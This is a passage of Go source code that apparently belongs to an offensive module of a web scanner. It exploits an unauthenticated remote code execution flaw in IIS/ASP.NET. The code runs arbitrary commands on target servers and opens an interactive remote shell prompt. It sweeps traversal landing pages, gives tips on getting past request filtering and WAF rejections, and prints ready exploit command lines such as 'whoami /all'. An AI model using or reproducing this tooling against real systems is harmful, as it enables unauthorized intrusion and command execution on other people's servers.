			// No cmd header for inline: the command lives inside the payload.
			status, _, payload, err := nemesSend(st, target, path, nil)
			traceLabel := styleTag + " " + nemesShortTarget(targetRel, o)
			if err != nil {
				nemesTrace(idx, total, traceLabel, path, "ERR: "+err.Error(), nil)
				netFails++
				res.status = err.Error()
				if netFails >= 3 {
					return res
				}
				continue
			}
			nemesTrace(idx, total, traceLabel, path, status, payload)
			netFails = 0
			res.status = status
			res.lastBody = string(payload)
			if strings.Contains(status, " 200 ") {
				res.ok = true
				res.viable++
				res.stdout = strings.TrimRight(string(payload), "\r\n")
				return res
			}
			if strings.Contains(status, " 500 ") {
				res.viable++
			}
			if o.stopOnFirst {
				return res
			}
		}
	}
	return res
}

func uuidNonce() string { return randAlnum(8) }

// nemesExecBody picks the right payload for one exec request. For the universal
// and page techniques it's the VB kind (shell/psi/stage). For the csharp
// technique the VB shell/psi/stage all collapse to the single C# shell payload
// (one request, stdout-in-body, ~218 bytes decoded). "inline" is csharp-only —
// it inlines the command into the payload instead of fetching it from a
// header, trading ~13 bytes off the fixed overhead for a payload that grows
// with the command length. Useful on targets whose edge rejects the ~218-byte
// shell form but accepts a shorter one for short commands.
func nemesExecBody(kind string, o nemesOptions, m *nemesMarks, nonce, command string) string {
	if o.technique == "csharp" {
		if kind == "inline" {
			// Command rides inline inside the payload's string literal; percent-
			// encode it so no quote / slash / space breaks the segment.
			return nemesBuildCSharpSegment("inline", "", nonce, "", nemesPct("/c "+command))
		}
		return nemesBuildCSharpSegment("shell", "", nonce, m.shellHdr, "")
	}
	return nemesPayloadText(kind, nemesNeedsColon(o.technique), m)
}

// nemesProgressSet updates the live status bar: phase ("nemesiis"), queue position
// ("[done/total]") for the CANDIDATE sweep (not the target list — that's already
// visible in the per-host header as "[N/M]"), and the directory slot (family +
// short landing). Uses the public setPhase/setDir/setQueue API, which handles
// --parallel and no-TTY/-q cases correctly (becomes a no-op when the bar is
// inactive).
func nemesProgressSet(done, total int, family, short string) {
	progress.setPhase("nemesiis")
	progress.setQueue(done, total)
	progress.setDir(family + ": " + short)
}

// nemesTrace prints one per-candidate line under -v, so an operator can watch
// each attempt go out and diagnose a specific candidate (which WinSxS build is
// serving what, which response body carried what text). -v 1 keeps the body to
// 80 chars; -v 2 raises it to ~400 and adds the full URL path.
//
// Lives on stdout via printHuman so it participates in --parallel host-buffering;
// a no-op when args.Output != "human" (JSON/ndjson/csv modes are machine-parsed
// anyway and already have the per-candidate data inline when they need it).
func nemesTrace(idx, total int, label, path, status string, body []byte) {
	if args.Verbosity == 0 || args.Output != "human" {
		return
	}
	bodyLimit := 80
	if args.Verbosity > 1 {
		bodyLimit = 400
	}
	// Collapse body whitespace so a multi-line HTML error doesn't blow the terminal.
	preview := strings.Join(strings.Fields(string(body)), " ")
	if len(preview) > bodyLimit {
		preview = preview[:bodyLimit] + "…"
	}
	head := fmt.Sprintf("    %s [%d/%d] %s -> %s",
		color.HiBlackString("[v]"), idx, total, label, status)
	if args.Verbosity > 1 {
		head += "  path=" + path
	}
	if preview != "" {
		head += "  " + color.HiBlackString("body=%q", preview)
	}
	printHuman(head)
}

// nemesDiagnose turns a common failure into an actionable hint.
func nemesDiagnose(status, body string) string {
	switch {
	case strings.Contains(status, "injection segment is") && strings.Contains(status, "> "):
		// Our own payload builder bailed before sending (UrlSegmentMaxLength budget
		// blown). Nothing to try remotely — the user should widen the budget or
		// pick a lighter payload mode.
		return "payload exceeded the 260-char http.sys segment budget before we even dispatched. If the target raised UrlSegmentMaxLength (registry), pass --nemesiis-max-segment <N> to match. Otherwise shorten --cmd or try a lighter --nemesiis-exec mode (shell is smaller than psi)."
	case strings.Contains(body, "IpRestrictionModule"):
		return "IP allowlist (IpRestrictionModule) blocked the request before ASP.NET, not a vulnerability signal. Send from an allowed network segment."
	case strings.Contains(body, "RequestFilteringModule"):
		return "RequestFilteringModule rejected the request (fileExtensions/hiddenSegments/denyUrlSequences)."
	case strings.Contains(body, "UrlAuthorizationModule"):
		return "UrlAuthorizationModule rejected this path (web.config authorization rules)."
	case strings.Contains(status, "302"):
		return "302 redirect: usually an auth wall (compile happens after AuthorizeRequest) or a not-found jump: a common not-found cause is targetFramework >= 4.6.2 (legacy '...' handling off)."
	case strings.Contains(status, "400"):
		return "400: rejected by http.sys/ASP.NET. Likely targetFramework >= 4.6.2, a lowered maxUrlLength, or not ASP.NET Framework."
	case strings.Contains(status, "404"):
		return "404: traversal did not land on a real page. The WinSxS directory name probably does not match (try --nemesiis-winsxs), or the webroot is not on C:."
	case strings.Contains(status, "500"):
		return "500: the page parsed but compile/exec failed: payload did not compile, or the target is patched (post 2026-12-08)."
	case strings.Contains(status, "403"):
		return "403: rejected at the IIS level (requestFiltering / WAF)."
	}
	return "No hit. Re-run with -v, pin --nemesiis-winsxs, or try --nemesiis-technique page-cookieless --nemesiis-page /v.aspx."
}

// ---------------------------------------------------------------------------
// Standalone mode: --nemesiis [--cmd ...]
// ---------------------------------------------------------------------------

func nemesOptionsFromArgs() nemesOptions {
	o := nemesOptions{
		technique:   args.NemesTechnique,
		page:        args.NemesPage,
		basePath:    args.NemesBasePath,
		dots:        args.NemesDots,
		maxSegment:  args.NemesMaxSegment,
		winsxs:      args.NemesWinsxs,
		candidates:  nemesDefaultCandidates(),
		execMode:    args.NemesExec,
		urlStyle:    args.NemesURLStyle,
		stopOnFirst: args.NemesStopOnFirst,
	}
	if o.execMode == "" {
		o.execMode = "temp"
	}
	if o.urlStyle == "" {
		o.urlStyle = "plain"
	}
	if o.basePath == "" {
		o.basePath = "/"
	}
	if o.dots <= 0 {
		o.dots = nemesDotsDefault
	}
	if o.maxSegment <= 0 {
		o.maxSegment = nemesMaxSegmentDefault
	}
	if o.technique == "" {
		o.technique = "auto"
	}
	return o
}

// nemesCheckAuto drives the multi-technique check sweep: universal first (full
// WinSxS corpus + PSWA/RDWeb + SFN 8.3 aliases), then csharp (6 Microsoft.NET
// landings), stopping on the first confirmed hit. Returns the res and the
// technique that landed ("" if nothing confirmed). This is the standalone-mode
// peer of nemesIISAuto, scoped to one explicit target the operator asked about —
// so it always uses the FULL lists (no --auto head truncation) and does NOT
// gate on Server: IIS (the operator already pointed at the host).
func nemesCheckAuto(st *httpStats, target string, base nemesOptions) (nemesCheckResult, string) {
	type phase struct {
		technique string
		cands     []string
	}
	phases := []phase{
		{technique: "universal", cands: nemesDefaultCandidates()},
		{technique: "csharp", cands: append([]string(nil), nemesCSharpPages...)},
	}
	// Honour an operator-pinned --nemesiis-winsxs by routing it to universal only
	// (the pin is a WinSxS dir name, not a Microsoft.NET path).
	if len(base.winsxs) > 0 {
		phases = []phase{{technique: "universal", cands: nil}}
	}
	var last nemesCheckResult
	for _, p := range phases {
		o := base
		o.technique = p.technique
		if p.cands != nil {
			if p.technique == "csharp" {
				o.winsxs = p.cands
			} else {
				o.candidates = p.cands
			}
		}
		res := nemesCheck(st, target, o)
		last = res
		if res.vulnerable {
			return res, p.technique
		}
	}
	return last, ""
}

// runNemesIIS drives standalone --nemesiis: check each target, exec --cmd on it,
// or (--nemesiis-shell) open an interactive REPL against it.
func runNemesIIS(urls []string, st *httpStats) {
	o := nemesOptionsFromArgs()
	command := args.NemesCmd

	var targets []string
	for _, u := range urls {
		for _, part := range strings.Split(u, ",") {
			if part = strings.TrimSpace(part); part != "" {
				targets = append(targets, part)
			}
		}
	}

	total := len(targets)
	for i, target := range targets {
		switch {
		case args.NemesShell:
			nemesRunShellTarget(st, target, o)
		case command != "":
			nemesRunExecTarget(st, target, o, command, i+1, total)
		default:
			nemesRunCheckTarget(st, target, o, i+1, total)
		}
	}
}

// nemesTargetTag renders a "[i/N]" prefix for the header and status bar when the
// operator passed more than one target (-l/@file/stdin). Hidden for a single
// target so the per-URL output stays compact.
func nemesTargetTag(idx, total int) string {
	if total <= 1 {
		return ""
	}
	return fmt.Sprintf("[%d/%d] ", idx, total)
}

func nemesRunCheckTarget(st *httpStats, target string, o nemesOptions, idx, total int) {
	printHuman() // blank line after the banner, like printFingerprintSummary
	printHuman(color.New(color.FgWhite, color.Bold).Sprint("[NEMESIIS] "),
		color.HiBlueString("%s", nemesTargetTag(idx, total))+target,
		color.HiBlackString("(CVE-2026-142748, technique=%s)", o.technique))

	var res nemesCheckResult
	hitTechnique := o.technique
	if o.technique == "auto" {
		res, hitTechnique = nemesCheckAuto(st, target, o)
		if hitTechnique == "" {
			// No technique landed — report the last one's diagnosis.
			hitTechnique = "auto (universal+csharp)"
		}
	} else {
		res = nemesCheck(st, target, o)
	}

	if res.vulnerable {
		machine := res.machine
		if machine == "" {
			machine = "(body rewritten / csharp has no machine channel)"
		}
		printHuman(color.New(color.FgHiRed, color.Bold).Sprintf("    [VULNERABLE] unauthenticated RCE confirmed via %s, machine=%s", hitTechnique, machine))
		if res.landing != "" {
			printHuman(color.HiBlackString("    landed via %s (channel: %s)", res.landing, res.via))
		}
		// Suggest the right exploit invocation for the technique that landed:
		// csharp can't use the default temp exec mode (VB-only payload).
		if hitTechnique == "csharp" {
			printHuman(color.HiBlackString("    exploit:  shortscan --nemesiis --nemesiis-technique csharp --nemesiis-exec shell --cmd \"whoami\" %s", target))
		} else {
			printHuman(color.HiBlackString("    exploit:  shortscan --nemesiis --cmd \"whoami /all\" %s", target))
		}
	} else {
		printHuman(color.HiGreenString("    not confirmed vulnerable (%d candidate(s) tried, top status %q)", res.tried, res.topStatus))
		printHuman(color.HiBlackString("    %s", nemesDiagnose(res.topStatus, res.lastBody)))
	}
	if args.Output != "human" {
		printJSON(nemesOutput{
			Type: "nemesiis", Cve: "CVE-2026-142748", Mode: "check", Target: target,
			Technique: hitTechnique, Vulnerable: res.vulnerable, Machine: res.machine, Landing: res.landing,
		})
	}
}

func nemesRunExecTarget(st *httpStats, target string, o nemesOptions, command string, idx, total int) {
	printHuman() // blank line after the banner
	printHuman(color.New(color.FgWhite, color.Bold).Sprint("[NEMESIIS] "),
		color.HiBlueString("%s", nemesTargetTag(idx, total))+target,
		color.HiBlackString("(CVE-2026-142748 exec, technique=%s)", o.technique))
	printHuman(color.HiBlackString("    command: %s", command))
	res := nemesExec(st, target, o, command, 3, 500*time.Millisecond)
	// Report the technique that actually landed (may differ from o.technique when
	// o.technique="auto" swept universal→csharp).
	tech := res.landedTechnique
	if tech == "" {
		tech = o.technique
	}
	if res.ok {
		if o.technique == "auto" && tech != "" {
			printHuman(color.HiBlackString("    (sweep landed via %s, exec=%s)", tech, res.landedExecMode))
		}
		printHuman(color.New(color.FgHiRed, color.Bold).Sprint("    [RCE] command executed:"))
		if res.stdout != "" {
			printHuman(res.stdout)
		}
		if res.stderr != "" {
			printHuman(color.HiYellowString("    [stderr] %s", res.stderr))
		}
	} else if res.viable == 0 {
		printHuman(color.HiGreenString("    no candidate reached compilation (%d tried, last %q)", res.tried, res.status))
		printHuman(color.HiBlackString("    %s", nemesDiagnose(res.status, res.lastBody)))
	} else if o.execMode == "shell" {
		printHuman(color.HiYellowString("    page compiled but no stdout captured (last %q)", res.status))
		printHuman(color.HiBlackString("    the command may have raised (no Try/Catch in shell mode) or produced no output; try --nemesiis-exec temp for stderr."))
	} else {
		printHuman(color.HiYellowString("    command sent (page compiled) but output could not be read back (spawn %q)", res.status))
		printHuman(color.HiBlackString("    likely %%TEMP%% not writable, the app pool is recycling, or an EDR blocked the command line."))
	}
	if args.Output != "human" {
		printJSON(nemesOutput{
			Type: "nemesiis", Cve: "CVE-2026-142748", Mode: "exec", Target: target,
			Technique: tech, Vulnerable: res.ok,
		})
	}
}

// nemesRunShellTarget is the interactive REPL: a prompt that takes commands from
// stdin and runs each one via the configured exec mode. The first command sweeps
// the full candidate list to find a working landing page; subsequent commands
// reuse that landing (pinned into o.winsxs), so each follow-up costs 1-2 requests
// instead of ~60. Ctrl-D (EOF) or /exit closes the session.
func nemesRunShellTarget(st *httpStats, target string, o nemesOptions) {
	printHuman() // blank line after the banner
	printHuman(color.New(color.FgWhite, color.Bold).Sprint("[NEMESIIS SHELL] "), target,
		color.HiBlackString("(CVE-2026-142748, technique=%s, exec=%s)", o.technique, o.execMode))
	printHuman(color.HiBlackString("    Ctrl-D or /exit to close; /landing to show the cached candidate."))

	hostHdr := target
	if u, err := nurl.Parse(target); err == nil && u.Host != "" {
		hostHdr = u.Host
	}
	prompt := color.New(color.FgCyan, color.Bold).Sprintf("nemesiis@%s$ ", hostHdr)

	scanner := bufio.NewScanner(os.Stdin)
	scanner.Buffer(make([]byte, 0, 64*1024), 1024*1024) // allow long one-liners

	landing := ""
	for {
		fmt.Fprint(outputWriter, prompt)
		if !scanner.Scan() {
			printHuman(color.HiBlackString("    [EOF]"))
			return
		}
		line := strings.TrimSpace(scanner.Text())
		if line == "" {
			continue
		}
		if line == "/exit" || line == "/quit" {
			return
		}
		if line == "/landing" {
			if landing == "" {
				printHuman(color.HiBlackString("    (no landing cached yet; run any command first)"))
			} else {
				printHuman(color.HiBlackString("    landing: %s", landing))
			}
			continue
		}

		// Cached landing: pin just that one candidate so each follow-up is cheap.
		// First command sweeps the whole list; on success, remember the landing it
		// hit and from the next call onwards skip the sweep entirely.
		runOpts := o
		if landing != "" {
			// Reuse the exact landing path: it goes into o.winsxs so
			// nemesResolveTargets returns it verbatim.
			runOpts.winsxs = []string{landing}
		}
		res := nemesExec(st, target, runOpts, line, 3, 500*time.Millisecond)
		if !res.ok {
			if res.viable == 0 {
				printHuman(color.HiRedString("    [no landing] %d candidate(s) tried, last %q", res.tried, res.status))
				printHuman(color.HiBlackString("    %s", nemesDiagnose(res.status, res.lastBody)))
			} else {
				printHuman(color.HiYellowString("    [compiled, no output] last %q", res.status))
			}
			// If the cached landing stopped working (app pool recycled, etc.), clear it so
			// the next command re-sweeps.
			if landing != "" && res.viable == 0 {
				printHuman(color.HiBlackString("    (cached landing stopped responding; next command will re-sweep)"))
				landing = ""
			}
			continue
		}
		// First successful run: memoise the winning landing path. On subsequent calls
		// the loop pins it, cutting each request down from ~60 to ~1-2.
		if landing == "" {
			// The exec functions don't return the landing index, but when winsxs is
			// unpinned we can recover it from the sweep: the last-tried candidate is
			// the one that hit (tempExec returns on first ok). Pin it going forward.
			landing = nemesLastLanding(o, res.tried)
			if landing != "" {
				printHuman(color.HiBlackString("    [cached landing: %s]", landing))
			}
		}
		if res.stdout != "" {
			printHuman(res.stdout)
		}
		if res.stderr != "" {
			printHuman(color.HiYellowString("[stderr] %s", res.stderr))
		}
	}
}

// nemesLastLanding returns the landing path at position (1-based) inside the
// candidate list that the shell just swept. Since nemesExec returns on the first
// ok result, position == res.tried is the hit. Used by the REPL to pin the hit
// for follow-up commands.
func nemesLastLanding(o nemesOptions, pos int) string {
	targets := nemesResolveTargets(o)
	if pos < 1 || pos > len(targets) {
		return ""
	}
	// targets stored as "Windows/WinSxS/<name>/<page>"; the shell wants the full
	// path so nemesResolveTargets echoes it back verbatim on the next call.
	return targets[pos-1]
}

// ---------------------------------------------------------------------------
// --auto / --full hook (quiet unless vulnerable, once per host)
// ---------------------------------------------------------------------------

var (
	nemesAutoMu   sync.Mutex
	nemesAutoDone = map[string]bool{}
)

// nemesIISAuto runs the CVE-2026-142748 check once per host under --auto/--full,
// silent unless the host is vulnerable (like runDesyncAuto). It only ever runs the
// check (never exec), and it never writes anything beyond the benign marker. Under
// plain --auto it tries the confirmed candidate head; --full tries the full list.
func nemesIISAuto(rawurl string, st *httpStats) {
	u, err := nurl.Parse(rawurl)
	if err != nil || u.Host == "" {
		return
	}
	key := u.Scheme + "://" + u.Host
	nemesAutoMu.Lock()
	if nemesAutoDone[key] {
		nemesAutoMu.Unlock()
		return
	}
	nemesAutoDone[key] = true
	nemesAutoMu.Unlock()

	// Technique sweep order: cheapest first, stop on the first confirmed hit.
	//   --auto: universal head (7 WinSxS dirs) + csharp head (1 landing) = ~8 req
	//   --full: universal full (~60 landings) + csharp full (6 landings) = ~66 req
	// page/page-cookieless need an operator-supplied --nemesiis-page and stay out.
	type phase struct {
		technique string
		cands     []string
	}
	phases := []phase{
		{technique: "universal", cands: nemesWinsxsAuto},
		{technique: "csharp", cands: nemesCSharpPages[:1]}, // v4.0.30319 x64: most common
	}
	if args.Full {
		phases = []phase{
			{technique: "universal", cands: nemesDefaultCandidates()},
			{technique: "csharp", cands: append([]string(nil), nemesCSharpPages...)},
		}
	}

	base := u.Scheme + "://" + u.Host + "/"
	var hit nemesCheckResult
	hitTechnique := ""
	for _, p := range phases {
		o := nemesOptions{
			technique:  p.technique,
			basePath:   "/",
			dots:       nemesDotsDefault,
			maxSegment: nemesMaxSegmentDefault,
		}
		// csharp consumes the candidates via winsxs (verbatim page paths); universal
		// via candidates (resolved into WinSxS/<name>/default.aspx when needed).
		if p.technique == "csharp" {
			o.winsxs = p.cands
		} else {
			o.candidates = p.cands
		}
		res := nemesCheck(st, base, o)
		if res.vulnerable {
			hit, hitTechnique = res, p.technique
			break
		}
	}
	if hitTechnique == "" {
		return
	}
	machine := hit.machine
	if machine == "" {
		machine = "(via header or csharp body-only)"
	}
	if args.Output == "human" {
		tag := color.New(color.FgHiRed, color.Bold).Sprint("[NEMESIIS RCE] ")
		printHumanFooter(tag, u.Host)
		printHumanFooter(color.HiRedString("    [VULNERABLE CVE-2026-142748] unauthenticated RCE CONFIRMED (technique=%s), machine=%s (landed via %s)", hitTechnique, machine, hit.landing))
		exploit := fmt.Sprintf("    exploit:  shortscan --nemesiis --cmd \"whoami /all\" %s", base)
		if hitTechnique == "csharp" {
			exploit = fmt.Sprintf("    exploit:  shortscan --nemesiis --nemesiis-technique csharp --nemesiis-exec shell --cmd \"whoami\" %s", base)
		}
		printHumanFooter(color.HiBlackString("%s", exploit))
	} else {
		printJSON(nemesOutput{
			Type: "nemesiis", Cve: "CVE-2026-142748", Mode: "check", Target: base,
			Technique: hitTechnique, Vulnerable: true, Machine: hit.machine, Landing: hit.landing,
		})
	}
}
